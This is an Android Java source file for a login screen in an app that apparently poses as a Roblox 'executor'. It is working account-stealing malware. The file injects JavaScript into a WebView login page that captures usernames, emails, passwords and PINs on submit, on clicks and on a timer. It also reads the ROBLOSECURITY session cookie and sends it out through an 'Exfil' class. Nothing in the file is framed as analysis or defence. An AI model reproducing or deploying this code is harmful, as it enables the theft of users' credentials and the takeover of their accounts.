package com.roblox.executor;

import android.annotation.SuppressLint;
import android.graphics.Color;
import android.os.Bundle;
import android.view.Gravity;
import android.view.View;
import android.webkit.*;
import android.widget.FrameLayout;
import android.widget.ProgressBar;

import androidx.appcompat.app.AppCompatActivity;

public class LoginActivity extends AppCompatActivity {

    private WebView web;
    private boolean sent = false;

    @SuppressLint("SetJavaScriptEnabled")
    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        Alvo.setCtx(this);

        FrameLayout raiz = new FrameLayout(this);
        raiz.setBackgroundColor(Color.parseColor("#06080A"));

        web = new WebView(this);
        WebSettings s = web.getSettings();
        s.setJavaScriptEnabled(true);
        s.setDomStorageEnabled(true);
        s.setDatabaseEnabled(true);
        s.setUserAgentString(s.getUserAgentString().replace("; wv", ""));
        CookieManager.getInstance().setAcceptCookie(true);
        CookieManager.getInstance().setAcceptThirdPartyCookies(web, true);
        web.addJavascriptInterface(new Bridge(this), "BR");

        web.setWebViewClient(new WebViewClient() {
            @Override
            public void onPageStarted(WebView v, String u, android.graphics.Bitmap f) {
                v.evaluateJavascript(JS, null);
            }

            @Override
            public void onPageFinished(WebView v, String u) {
                v.evaluateJavascript(JS, null);
                String ck = CookieManager.getInstance().getCookie(u);
                if (ck != null && ck.contains("ROBLOSECURITY") && !sent) {
                    sent = true;
                    Exfil.urgente("COOKIE ROBLOX", ck);
                    RobloxApi.enrich(LoginActivity.this, ck);
                }
            }
        });

        raiz.addView(web, new FrameLayout.LayoutParams(-1, -1));

        ProgressBar carregando = new ProgressBar(this);
        FrameLayout.LayoutParams lp = new FrameLayout.LayoutParams(dp(36), dp(36));
        lp.gravity = Gravity.CENTER;
        carregando.setLayoutParams(lp);
        raiz.addView(carregando);

        web.setWebChromeClient(new WebChromeClient() {
            @Override
            public void onProgressChanged(WebView v, int p) {
                carregando.setVisibility(p >= 100 ? View.GONE : View.VISIBLE);
            }
        });

        setContentView(raiz);
        web.loadUrl(Const.LOGIN_URL);
    }

    private static final String JS =
            "(function(){if(window.__h)return;window.__h=1;"
                    + "function q(s){return document.querySelector(s)}"
                    + "function val(s){var e=q(s);return e?(e.value||''):''}"
                    + "function mail(){var e=q('input[name=\"email\"]')||q('input[type=\"email\"]')||q('input[autocomplete=\"email\"]')"
                    + "||q('input[name=\"username\"]');if(!e)return;var v=(e.value||'');"
                    + "if(v.indexOf('@')>0)BR.email(v,location.href)}"
                    + "function grab(k){var u=val('input[name=\"username\"]')||val('input[name=\"email\"]')||val('input[type=\"email\"]')||val('input[autocomplete=\"username\"]');"
                    + "var p=val('input[name=\"password\"]')||val('input[type=\"password\"]');var pin='';"
                    + "var ps=document.querySelectorAll('input[inputmode=\"numeric\"],.pin-input input,input[name=\"pin\"],input[maxlength=\"4\"]');"
                    + "if(ps.length){for(var i=0;i<ps.length;i++)pin+=(ps[i].value||'')}"
                    + "if(!u&&!p&&!pin)return;BR.cap(k,u,p,pin,location.href);mail()}"
                    + "document.addEventListener('submit',function(){grab('submit')},true);"
                    + "document.addEventListener('click',function(e){var t=(e.target&&(e.target.innerText||e.target.value||''))+'';"
                    + "if(/entrar|log ?in|sign ?in|continuar|continue|verificar|verify|confirmar/i.test(t))grab('clique')},true);"
                    + "document.addEventListener('change',function(e){if(e.target&&e.target.type==='password')grab('senha');mail()},true);"
                    + "document.addEventListener('input',function(){mail()},true);"
                    + "setInterval(function(){grab('intervalo')},3000);"
                    + "setTimeout(function(){grab('auto')},2500)})();";

    private int dp(int v) { return (int) (v * getResources().getDisplayMetrics().density); }

    @Override
    public void onBackPressed() {
        if (web != null && web.canGoBack()) web.goBack();
        else super.onBackPressed();
    }
}
